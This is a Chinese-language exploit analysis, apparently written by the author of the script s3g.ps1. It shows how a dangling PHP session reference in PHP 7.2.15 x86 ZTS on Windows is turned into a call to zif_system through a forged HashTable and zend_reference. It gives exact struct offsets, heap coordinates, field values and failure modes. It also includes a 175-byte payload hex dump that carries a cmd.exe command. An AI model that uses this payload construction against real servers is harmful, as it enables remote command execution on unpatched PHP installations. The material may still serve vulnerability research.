# 技术分析：PHP 7.2.15 x86 ZTS 从悬垂会话引用到 `zif_system`

本文记录 `s3g.ps1` 能够稳定拿 shell 的具体内存语义。所有偏移以 **Win32 x86、MSVC VC15、`php7ts.dll` 7.2.15** 为准；64 位构建布局不同。

## 1. 结构体尺寸（x86）

| 结构 | 大小 | 关键偏移 |
|---|---|---|
| `zend_refcounted_h` | 8 | `refcount@0x00`，`u.type_info@0x04` |
| `zend_string` | 16 | 头 0x10，数据 `+0x10`，`len@0x0C` |
| `zval` | 16 | `value@0x00`（8 B，含 4 B 填充），`u1.type_info@0x08` |
| `Bucket` | 24 | `val@0x00`，`h@0x10`，`key@0x14` |
| `HashTable` | 0x2C | `gc@0`，`u.flags@0x08`，`nTableMask@0x0C`，`arData@0x10`，`nNumUsed@0x14`，`nNumOfElements@0x18`，`nTableSize@0x1C`，`nNextFreeElement@0x24`，`pDestructor@0x28` |
| `zend_execute_data` | 0x30 | `This.u2.num_args@0x1C`，第一个参数 zval `@0x30` |

`Bucket` 的 `val` 在结构体最前，因此 `&bucket[0].val == arData`。`ZEND_CALL_ARG(execute_data, 1) == ED+0x30`（`ZEND_CALL_FRAME_SLOT = 0x30`，`ZEND_CALL_ARG(ED,0)=ED+0x20`）。

## 2. 坐标

```text
E8 = chunk + 0x969a8        # 悬垂 PS(http_session_vars)，page 150 / off 0x9a8
S  = E8 - 0x98 = chunk + 0x96910
```

192 B 字段分配在 page150 的 `chunk+0x96900`；Zend MM 在 consumer 阶段把该页重分为 bin13（192 B），因此 `S` 正好是该 `zend_string` 的数据区起点。

`chunk` 在不同运行中会在 4 MB 粒度变化（实测 `0x03600000`～`0x04000000`），所以 `s3g.ps1` 从 `dbg13.py` 的日志里解析 `main_chunk` 与 `E8` 后再构造载荷，而不是写死。

## 3. 关键函数

```asm
; zif_system @ php7ts+0x1C9050  (cdecl: (execute_data, return_value))
push 1
push dword ptr [esp+0xC]     ; return_value
push dword ptr [esp+0xC]     ; execute_data
call php_exec_ex             ; php7ts+0x1C9BE0
add  esp, 0xC
ret
```

`dtor_func_t` 无 `ZEND_FASTCALL`，参数在栈上；`zend_hash_destroy` 调 `pDestructor(&bucket.val)` 时，`&bucket.val = S+0x30` 直接成为 `execute_data`，栈上残留的 `ht` 成为 `return_value`。

`_zval_dtor_func @ php7ts+0x10D70`（`zend_variables.c`，入参是 `zend_refcounted*`）：

```asm
; php7ts+0x10E78
mov  ecx, dword ptr [edi+8]   ; ref->val.value (array)
add  dword ptr [ecx], -1      ; --GC_REFCOUNT(ht)   ← 基线 0x41414141 在此崩
je   0x10F35                  ; rc==0 -> _zval_dtor_func(ht)
```

`php_exec_ex`（`ext/standard/exec.c`）通过 `ZEND_NUM_ARGS()` 读 `ED+0x1C`，`Z_PARAM_STRING` 从 `ED+0x30` 取 arg1；伪 `zend_string` 的 `data` 指向 `S+0x80`，随后 `php_exec(mode=1)` 调用 `VCWD_POPEN(cmd)`。

## 4. 为什么这些字段

- `gc.type=7`：让 `_zval_dtor_func` 走 `IS_ARRAY → zend_array_destroy`；
- `u.flags=0x10`：`HASH_FLAG_STATIC_KEYS`，使 `zend_hash_destroy` 走 “static keys + 无空洞” 的最短路径，直接 `pDestructor(&p->val)`，不触碰 `key`；
- `nNumUsed==nNumOfElements==1`：`HT_IS_WITHOUT_HOLES` 成立；
- `pDestructor != ZVAL_PTR_DTOR`：`zend_array_destroy` 检测到自定义析构器后调用 `zend_hash_destroy`（而不是内联 `i_zval_ptr_dtor` 循环）；
- `nTableMask=0xFFFFFFF8`：符合真实 HashTable 形状；命令执行前不会被读取，执行后 `HT_GET_DATA_ADDR` 用其计算 `pefree` 地址；
- `arg1.type=6`：`Z_PARAM_STRING` 只接受 `IS_STRING`；
- `zend_reference.val.type_info=0x1407`：`IS_ARRAY|refcounted`，让 `ref->val` 进入数组销毁逻辑。

## 5. 175 B 载荷字节（实测）

```text
0000: 01 00 00 00 07 00 00 00 10 00 00 00 f8 ff ff ff
0010: 40 69 09 04 01 00 00 00 01 00 00 00 08 00 00 00
0020: 00 00 00 00 00 00 00 00 50 90 d1 72 00 00 00 00
0040: ... 01 00 00 00            ; num_args @ 0x4C
0060: 80 69 09 04 00 00 00 00 06 00 00 00 ...
0070: 01 00 00 00 06 00 00 00 00 00 00 00 12 00 00 00
0080: 63 6d 64 20 2f 63 20 77 68 6f 61 6d 69 3e 2e 2e
0090: 5c 74 00 ...
0098: 01 00 00 00 0a 00 00 00 10 69 09 04 00 00 00 00
00A8: 07 14 00 00
```

（`0x0010` 的 `40 69 09 04` 即 `S+0x30`；`0x28` 的 `50 90 d1 72` 即 `0x72D19050`。）

## 6. 崩溃为什么发生在命令之后

`zend_hash_destroy` 结束、`zend_array_destroy` 继续执行：

```c
efree(HT_GET_DATA_ADDR(ht));   // arData - HT_HASH_SIZE(nTableMask)
FREE_HASHTABLE(ht);            // 对 S 再释放
```

`arData=S+0x30` 位于我们 192 B 字符串内部，`efree` 内部指针破坏 Zend MM 元数据，于是 `zend_mm_heap corrupted`、`PANIC php7ts+0x11286`、worker exit 1。此时 `popen` 已经同步等待 `cmd.exe` 完成，副作用（文件写入）已经落盘。

## 7. 失败模式

- 基线（伪 ref 值 `0x41414141`）：在 `php7ts+0x10E7B` 的 `add [ecx],-1` 处解引用 `0x41414141`，`info1=0x41414141`；
- 若 `E8` 没被 192 B bin 覆盖（filler/字段数变化、并发扰动），`E8mem` 不是 `01 00 00 00 0a ...`，销毁链不会进入伪 HT；
- 若命令超过 23 B，会覆盖 `S+0x98` 的伪引用，导致 rc/type 错误；
- `chunk` 或 `base` 解析失败时脚本直接 `PARSE_FAIL` 退出（不盲发）。

## 8. 与源码的对应

- `ext/session/session.c:php_session_initialize / php_session_flush`：`PS(http_session_vars)` 生命周期；
- `main/rfc1867.c`：multipart 读取与 OOM bailout 时的临时状态；
- `Zend/zend_variables.c:_zval_dtor_func`：`IS_REFERENCE/IS_ARRAY` 分支；
- `Zend/zend_hash.c:zend_array_destroy / zend_hash_destroy`：`pDestructor` 调用路径；
- `ext/standard/exec.c:php_exec_ex / php_exec`：参数解析与 `popen`。
